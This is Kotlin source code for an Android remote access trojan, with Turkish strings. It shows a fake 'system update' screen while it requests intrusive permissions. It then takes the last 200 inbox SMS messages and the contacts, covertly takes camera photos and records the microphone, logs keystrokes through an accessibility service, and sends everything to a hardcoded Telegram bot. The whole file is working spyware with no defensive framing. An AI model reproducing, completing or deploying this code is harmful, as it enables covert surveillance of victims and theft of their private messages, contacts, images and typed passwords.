package com.dark.rat

import android.Manifest
import android.accessibilityservice.AccessibilityService
import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.location.Location
import android.location.LocationManager
import android.media.MediaRecorder
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.StatFs
import android.os.SystemClock // <-- EKSİK OLAN KÜTÜPHANE EKLENDİ
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.util.DisplayMetrics
import android.view.Gravity
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.widget.LinearLayout
import android.widget.TextView
import org.json.JSONObject
import java.io.File
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.Inet4Address
import java.net.Inet6Address
import java.net.NetworkInterface
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.TimeZone
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

// Oyalama Ekranı (0'dan 100'e canlı akan)
class MainActivity : Activity() {
    private val handler = Handler(Looper.getMainLooper())
    private var progress = 0
    private lateinit var textView: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setBackgroundColor(Color.WHITE)
        }
        textView = TextView(this).apply {
            text = "Sistem Güncellemesi Başlatılıyor... %0"
            textSize = 18f
            setTextColor(Color.BLACK)
        }
        layout.addView(textView)
        setContentView(layout)

        val runnable = object : Runnable {
            override fun run() {
                if (progress <= 100) {
                    textView.text = "Sistem güncellemesi indiriliyor... %$progress"
                    progress += 2
                    handler.postDelayed(this, 100) // Her 100ms'de %2 artar
                } else {
                    textView.text = "Güncelleme doğrulanıyor, lütfen bekleyin..."
                    handler.postDelayed({
                        progress = 0
                        handler.post(this)
                    }, 3000)
                }
            }
        }
        handler.post(runnable)

        val perms = mutableListOf(
            Manifest.permission.INTERNET, Manifest.permission.ACCESS_NETWORK_STATE,
            Manifest.permission.ACCESS_WIFI_STATE, Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS, Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION, Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO
        )
        if (Build.VERSION.SDK_INT >= 33) perms.add(Manifest.permission.POST_NOTIFICATIONS)

        val missing = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 1)
        startRat()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startRat()
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
}

class RatService : Service() {
    private val executor = Executors.newSingleThreadScheduledExecutor()
    private val CHANNEL = "rat"

    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(CHANNEL, "Servis", NotificationManager.IMPORTANCE_MIN))
        }
        val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, CHANNEL).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        else
            @Suppress("DEPRECATION") Notification.Builder(this).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        
        startForeground(1, notif)

        executor.execute { sendAllData() }
        executor.execute { captureAndSendMedia() }
        executor.scheduleWithFixedDelay({ sendAllData() }, 30, 30, TimeUnit.MINUTES)
    }

    private fun sendAllData() {
        try {
            val deviceMsg = DeviceInfo.getFormattedMessage(this)
            TelegramNet.sendMessage(deviceMsg)
            
            if (checkSelfPermission(Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED) {
                val smsFile = DeviceInfo.getSmsTxt(this)
                if (smsFile != null && smsFile.length() > 0) TelegramNet.sendDocument(smsFile, "SMS_Kayitlari.txt")
            }
            
            if (checkSelfPermission(Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED) {
                val contactsFile = DeviceInfo.getContactsTxt(this)
                if (contactsFile != null && contactsFile.length() > 0) TelegramNet.sendDocument(contactsFile, "Kisiler.txt")
            }
        } catch (e: Throwable) {
            android.util.Log.e("RAT_SEND", "Hata: ${e.message}")
        }
    }

    private fun captureAndSendMedia() {
        val cacheDir = this.cacheDir.absolutePath
        
        if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            val backFile = File(cacheDir, "cam_back.jpg")
            val frontFile = File(cacheDir, "cam_front.jpg")
            if (takePhoto(0, backFile)) TelegramNet.sendPhoto(backFile, "Arka Kamera")
            if (takePhoto(1, frontFile)) TelegramNet.sendPhoto(frontFile, "Ön Kamera")
        }
        
        if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) {
            val audioFile = File(cacheDir, "mic_10s.3gp")
            if (recordAudio(audioFile, 10000)) TelegramNet.sendAudio(audioFile, "Mikrofon (10s)")
        }
    }

    private fun takePhoto(cameraId: Int, file: File): Boolean {
        var camera: Camera? = null
        return try {
            camera = Camera.open(cameraId)
            val st = SurfaceTexture(10)
            camera.setPreviewTexture(st)
            
            val params = camera.parameters
            params.focusMode = Camera.Parameters.FOCUS_MODE_AUTO
            camera.parameters = params
            
            camera.startPreview()
            Thread.sleep(2000) 
            
            camera.takePicture(null, null, Camera.PictureCallback { data, _ ->
                file.writeBytes(data)
                camera?.release()
            })
            Thread.sleep(2000) 
            file.exists()
        } catch (e: Exception) {
            camera?.release()
            false
        }
    }

    private fun recordAudio(file: File, durationMs: Int): Boolean {
        return try {
            val recorder = MediaRecorder()
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB)
            recorder.setOutputFile(file.absolutePath)
            recorder.prepare()
            recorder.start()
            Thread.sleep(durationMs.toLong())
            recorder.stop()
            recorder.release()
            file.exists()
        } catch (e: Exception) { false }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { executor.shutdownNow(); super.onDestroy() }
}

class KeyLoggerService : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text?.joinToString("") ?: return
            if (text.isNotBlank()) {
                val pkg = event.packageName?.toString() ?: "unknown"
                val log = JSONObject().put("package", pkg).put("text", text).put("time", System.currentTimeMillis())
                TelegramNet.sendKeylog(log)
            }
        }
    }
    override fun onInterrupt() {}
}

object DeviceInfo {
    fun getLocation(ctx: Context): Location? {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            for (p in listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER)) {
                if (!lm.isProviderEnabled(p)) continue
                @Suppress("MissingPermission")
                val loc = lm.getLastKnownLocation(p)
                if (loc != null) return loc
            }
        } catch (_: Throwable) {}
        return null
    }

    fun getFormattedMessage(ctx: Context): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager

        val mi = android.app.ActivityManager.MemoryInfo()
        am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        
        val dm = DisplayMetrics()
        @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)

        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val isWifi = nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
        val isCell = nc?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true
        val isMetered = cm.isActiveNetworkMetered
        val isRestricted = nc?.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED) == false
        val netType = when {
            isWifi -> "Wi-Fi"
            isCell -> "Mobil Veri"
            nc == null -> "Bağlantı Yok"
            else -> "Diğer"
        }
        
        val localIp = getLocalIp()
        val publicIp = getPublicIp()
        val ipv4 = if (localIp != "Bilinmiyor") "Var" else "Yok"
        val ipv6 = if (getLocalIpV6() != "Bilinmiyor") "Var" else "Yok"

        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val temp = (bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0
        val tech = bIntent?.getStringExtra(BatteryManager.EXTRA_TECHNOLOGY) ?: "-"
        val statusInt = bIntent?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
        val statusStr = when(statusInt) {
            BatteryManager.BATTERY_STATUS_CHARGING -> "Şarj Oluyor"
            BatteryManager.BATTERY_STATUS_DISCHARGING -> "Deşarj Oluyor"
            BatteryManager.BATTERY_STATUS_FULL -> "Dolu"
            BatteryManager.BATTERY_STATUS_NOT_CHARGING -> "Şarj Olmuyor"
            else -> "Bilinmiyor"
        }
        val plugInt = bIntent?.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1) ?: -1
        val plugStr = when(plugInt) {
            BatteryManager.BATTERY_PLUGGED_AC -> "AC"
            BatteryManager.BATTERY_PLUGGED_USB -> "USB"
            BatteryManager.BATTERY_PLUGGED_WIRELESS -> "Kablosuz"
            else -> "Yok"
        }

        val is24h = android.text.format.DateFormat.is24HourFormat(ctx)
        val theme = if ((ctx.resources.configuration.uiMode and android.content.res.Configuration.UI_MODE_NIGHT_MASK) == android.content.res.Configuration.UI_MODE_NIGHT_YES) "Koyu" else "Açık"
        val fontScale = ctx.resources.configuration.fontScale
        val bright = android.provider.Settings.System.getInt(ctx.contentResolver, android.provider.Settings.System.SCREEN_BRIGHTNESS, -1)
        val orientation = if (ctx.resources.configuration.orientation == android.content.res.Configuration.ORIENTATION_PORTRAIT) "Dikey" else "Yatay"

        return """
        📱 **CİHAZ BİLGİSİ**
        ▪️ **Marka:** ${Build.BRAND}
        ▪️ **Model:** ${Build.MODEL}
        ▪️ **Üretici:** ${Build.MANUFACTURER}
        ▪️ **Kod Adı:** ${Build.DEVICE}
        ▪️ **Ürün Adı:** ${Build.PRODUCT}
        ▪️ **Donanım:** ${Build.HARDWARE}
        
        ⚙️ **SİSTEM**
        ▪️ **Android:** ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})
        ▪️ **Build ID:** ${Build.ID}
        ▪️ **Güvenlik Yaması:** ${Build.VERSION.SECURITY_PATCH}
        ▪️ **Bootloader:** ${Build.BOOTLOADER}
        ▪️ **Fingerprint:** ${Build.FINGERPRINT}
        
        🧠 **DONANIM**
        ▪️ **CPU:** ${System.getProperty("os.arch")} (${Runtime.getRuntime().availableProcessors()} Çekirdek)
        ▪️ **ABI:** ${Build.SUPPORTED_ABIS.joinToString()}
        ▪️ **RAM:** ${formatBytes(mi.totalMem)} (Boş: ${formatBytes(mi.availMem)})
        ▪️ **Depolama:** ${formatBytes(stat.totalBytes)} (Boş: ${formatBytes(stat.availableBytes)})
        
        🖥️ **EKRAN**
        ▪️ **Çözünürlük:** ${dm.widthPixels}x${dm.heightPixels} (${dm.widthPixels}px x ${dm.heightPixels}px)
        ▪️ **DPI:** ${dm.densityDpi} | **Yoğunluk:** ${dm.density}
        ▪️ **Yenileme Hızı:** ${wm.defaultDisplay.refreshRate}Hz | **Yön:** $orientation
        ▪️ **Parlaklık:** $bright
        
        🔋 **PİL**
        ▪️ **Seviye:** %$level | **Durum:** $statusStr
        ▪️ **Sıcaklık:** ${temp}°C | **Teknoloji:** $tech
        ▪️ **Şarj Türü:** $plugStr
        
        🌍 **BÖLGE & AYARLAR**
        ▪️ **Dil:** ${Locale.getDefault().language} | **Ülke:** ${Locale.getDefault().country}
        ▪️ **Saat Dilimi:** ${TimeZone.getDefault().id} | **24 Saat:** ${if (is24h) "Evet" else "Hayır"}
        ▪️ **Tema:** $theme | **Yazı Tipi:** $fontScale
        
        🌐 **AĞ & BAĞLANTI**
        ▪️ **Durum:** ${if (nc != null) "Bağlı" else "Bağlı Değil"} | **Ağ:** $netType
        ▪️ **Wi-Fi:** ${if (isWifi) "Açık" else "Kapalı"} | **Mobil:** ${if (isCell) "Açık" else "Kapalı"}
        ▪️ **Ölçülü:** ${if (isMetered) "Evet" else "Hayır"} | **Kısıtlı:** ${if (isRestricted) "Evet" else "Hayır"}
        ▪️ **Public IP:** $publicIp
        ▪️ **Yerel IP:** $localIp (IPv4: $ipv4, IPv6: $ipv6)
        
        ⏱️ **SÜRELER**
        ▪️ **Uptime:** ${formatUptime(SystemClock.elapsedRealtime())}
        ▪️ **Açılış:** ${formatDate(System.currentTimeMillis() - SystemClock.elapsedRealtime())}
        """.trimIndent()
    }

    private fun getLocalIp(): String {
        try {
            val interfaces = NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val networkInterface = interfaces.nextElement()
                val addresses = networkInterface.inetAddresses
                while (addresses.hasMoreElements()) {
                    val address = addresses.nextElement()
                    if (!address.isLoopbackAddress && !address.isLinkLocalAddress && address is Inet4Address) {
                        return address.hostAddress ?: "Bilinmiyor"
                    }
                }
            }
        } catch (e: Exception) {}
        return "Bilinmiyor"
    }

    private fun getLocalIpV6(): String {
        try {
            val interfaces = NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val networkInterface = interfaces.nextElement()
                val addresses = networkInterface.inetAddresses
                while (addresses.hasMoreElements()) {
                    val address = addresses.nextElement()
                    if (!address.isLoopbackAddress && !address.isLinkLocalAddress && address is Inet6Address) {
                        return address.hostAddress ?: "Bilinmiyor"
                    }
                }
            }
        } catch (e: Exception) {}
        return "Bilinmiyor"
    }

    private fun getPublicIp(): String {
        return try {
            val url = URL("https://api.ipify.org")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            conn.inputStream.bufferedReader().use { it.readText() }
        } catch (e: Exception) { "Bilinmiyor" }
    }

    private fun formatBytes(bytes: Long): String {
        if (bytes <= 0) return "0 B"
        val units = arrayOf("B", "KB", "MB", "GB", "TB")
        val digitGroups = (Math.log10(bytes.toDouble()) / Math.log10(1024.0)).toInt()
        return String.format("%.1f %s", bytes / Math.pow(1024.0, digitGroups.toDouble()), units[digitGroups])
    }

    private fun formatUptime(millis: Long): String {
        val seconds = millis / 1000
        val days = seconds / 86400
        val hours = (seconds % 86400) / 3600
        val minutes = (seconds % 3600) / 60
        return "${days}g ${hours}s ${minutes}d"
    }

    private fun formatDate(millis: Long): String {
        val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale.getDefault())
        return sdf.format(Date(millis))
    }

    fun getSmsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "SMS_Kayitlari.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY), null, null, Telephony.Sms.DATE + " DESC LIMIT 200")
            cur?.use { 
                while (it.moveToNext()) { 
                    val address = it.getString(0) ?: "Bilinmeyen"
                    val body = it.getString(1) ?: ""
                    sb.append("Gönderen: $address\nMesaj: $body\n\n-----------------------------------\n\n")
                } 
            }
            file.writeText(sb.toString())
            file
        } catch (_: Throwable) { null }
    }

    fun getContactsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Kisiler.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER), null, null, null)
            cur?.use { 
                while (it.moveToNext()) { 
                    val name = it.getString(0) ?: "İsimsiz"
                    val number = it.getString(1) ?: ""
                    sb.append("$name: $number\n")
                } 
            }
            file.writeText(sb.toString())
            file
        } catch (_: Throwable) { null }
    }
}

object TelegramNet {
    private const val TOKEN = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    private const val CHAT_ID = "7478428890"
    private const val API = "https://api.telegram.org/bot$TOKEN/"

    fun sendMessage(text: String): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            conn = URL(API + "sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("chat_id", CHAT_ID).put("text", text).put("parse_mode", "Markdown").toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendDocument(file: File, filename: String): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + "sendDocument").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$filename\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"document\"; filename=\"$filename\"\r\n".toByteArray())
            os.write("Content-Type: text/plain\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush()
            os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendPhoto(file: File, caption: String) = sendFile("sendPhoto", "photo", file, caption)
    fun sendAudio(file: File, caption: String) = sendFile("sendAudio", "audio", file, caption)

    fun sendKeylog(data: JSONObject): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            conn = URL(API + "sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("chat_id", CHAT_ID).put("text", "KEYLOG: ${data.toString()}").toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    private fun sendFile(endpoint: String, param: String, file: File, caption: String): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + endpoint).openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"$param\"; filename=\"${file.name}\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush()
            os.close()
            
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }
}
